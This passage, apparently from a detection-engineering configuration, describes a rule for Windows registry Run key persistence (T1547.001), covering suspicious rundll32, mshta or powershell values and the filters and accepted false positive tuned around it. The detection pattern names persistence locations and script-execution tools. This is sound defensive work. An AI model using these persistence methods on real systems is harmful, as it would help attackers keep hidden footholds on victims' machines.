        catches: "Values set under Run, RunOnce or the policy Run key whose data starts rundll32, mshta or powershell, or a file in Public, ProgramData or Temp.",
        accepted: "The Logitech LogiLDA value through rundll32, accepted within the budget of one false hit; its fixed System32 data would also allow an exact-match filter.",
        filters: "Drive mapping only for the exact mapdrives.ps1 on the NETLOGON share; installer resumes only for RunOnce plus Package Cache plus /burn.runonce.",
        attack: "T1547.001 Registry Run Keys / Startup Folder",
      } },
    },
  ],
};
